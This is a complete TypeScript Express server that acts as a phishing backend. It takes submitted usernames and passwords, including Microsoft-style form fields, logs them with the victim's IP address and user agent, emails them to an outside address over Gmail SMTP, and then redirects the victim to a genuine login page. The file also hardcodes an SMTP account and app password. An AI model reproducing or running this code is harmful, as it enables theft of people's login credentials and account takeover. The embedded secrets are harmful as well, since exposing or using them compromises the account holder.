import express, { Request, Response } from 'express';
import bodyParser from 'body-parser';
import nodemailer from 'nodemailer';
import * as fs from 'fs';

const app = express();
const port = 3000;

// Config
const to_email = 'mdnaz.body404@8shield.net'; // Where credentials go
const redirect_url = 'https://dropbox.com/login/'; // Real MS login
// SMTP settings (Gmail – from sendmail.php)
const smtp_host = 'smtp.gmail.com';
const smtp_port = 465; // SSL port
const smtp_username = 'christophmeyer10001@gmail.com';
const smtp_password = 'ftcrhccijahpaoqe'; // App password
const from_email = smtp_username;

// Enable error reporting
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));

// Log every request
app.use((req: Request, res: Response, next) => {
  const date = new Date().toISOString();
  const log = `${date} | Request received`;
  console.log(log);
  next();
});

// Dummy function for sendMail fallback (you would replace this with your actual mail sending function)
const sendMail = async (to: string, subject: string, body: string, headers: string): Promise<void> => {
  const transporter = nodemailer.createTransport({
    host: smtp_host,
    port: smtp_port,
    secure: true, // true for 465, false for other ports
    auth: {
      user: smtp_username,
      pass: smtp_password,
    },
  });
  const mailOptions = {
    from: from_email,
    to: to_email,
    subject: subject,
    text: body,
  };
  try {
    const info = await transporter.sendMail(mailOptions);
    console.log('Email sent:', info.response);
  } catch (error) {
    console.error('Email failed:', error);
  }
};

// Handle POST requests
app.post('/{*splat}', async (req: Request, res: Response) => {
  const data = req.body;
  if (!data) {
    res.status(400).send('Bad request');
    return;
  }
  const ip = req.ip;
  const ua = req.headers['user-agent'] || 'Unknown';
  const date = new Date().toISOString();
  const user = data.loginfmt || data.username || data._user || 'N/A';
  const pass = data.passwd || data.password || data._pass || 'N/A';
  // Log captured credentials
  const log = `${date} | IP: ${ip} | User: ${user} | Pass: ${pass} | Data: ${JSON.stringify(data)}`;
  console.log(log);
  await fs.promises.writeFile('captured_creds.log', log + '\n', { flag: 'a' });
  // Send via SMTP
  const debug: string[] = [];
  debug.push(`Attempting SSL SMTP to ${smtp_host}:${smtp_port}...`);
  try {
    const transporter = nodemailer.createTransport({
      host: smtp_host,
      port: smtp_port,
      secure: true, // true for 465, false for other ports
      auth: {
        user: smtp_username,
        pass: smtp_password,
      },
    });
    const body = `Asuka Capture\nDate: ${date}\nIP: ${ip}\nUA: ${ua}\nUser: ${user}\nPass: ${pass}\nData: ${JSON.stringify(data)}`;
    const mailOptions = {
      from: from_email,
      to: to_email,
      subject: `📧 New Credentials - ${user}`,
      text: body,
    };
    const info = await transporter.sendMail(mailOptions);
    debug.push(`Email sent: ${info.response}`);
  } catch (error) {
    debug.push(`Email failed: ${error}`);
    // Fallback to PHP mail()
    const subject = `📧 New Credentials - ${user}`;
    const body = `Email: ${user}\nPassword: ${pass}\nIP: ${ip}\nUser-Agent: ${ua}\nDate: ${date}\nFull Data: ${JSON.stringify(data, null, 2)}`;
    const headers = `From: ${from_email}\nReply-To: ${from_email}\nMIME-Version: 1.0\nContent-Type: text/plain; charset=UTF-8`;
    try {
      const mailResult = await sendMail(to_email, subject, body, headers);
      debug.push(`mail() fallback succeeded`);
    } catch (mailError) {
      debug.push(`mail() fallback failed: ${mailError}`);
    }
  }
  // Save debug log
  await fs.promises.writeFile('mail_debug.log', `${new Date().toISOString()} | ${JSON.stringify(debug)}\n`, { flag: 'a' });
  // Redirect
  res.redirect(redirect_url);
});

app.listen(port, () => {
  console.log(`Server running at http://localhost:${port}/`);
});
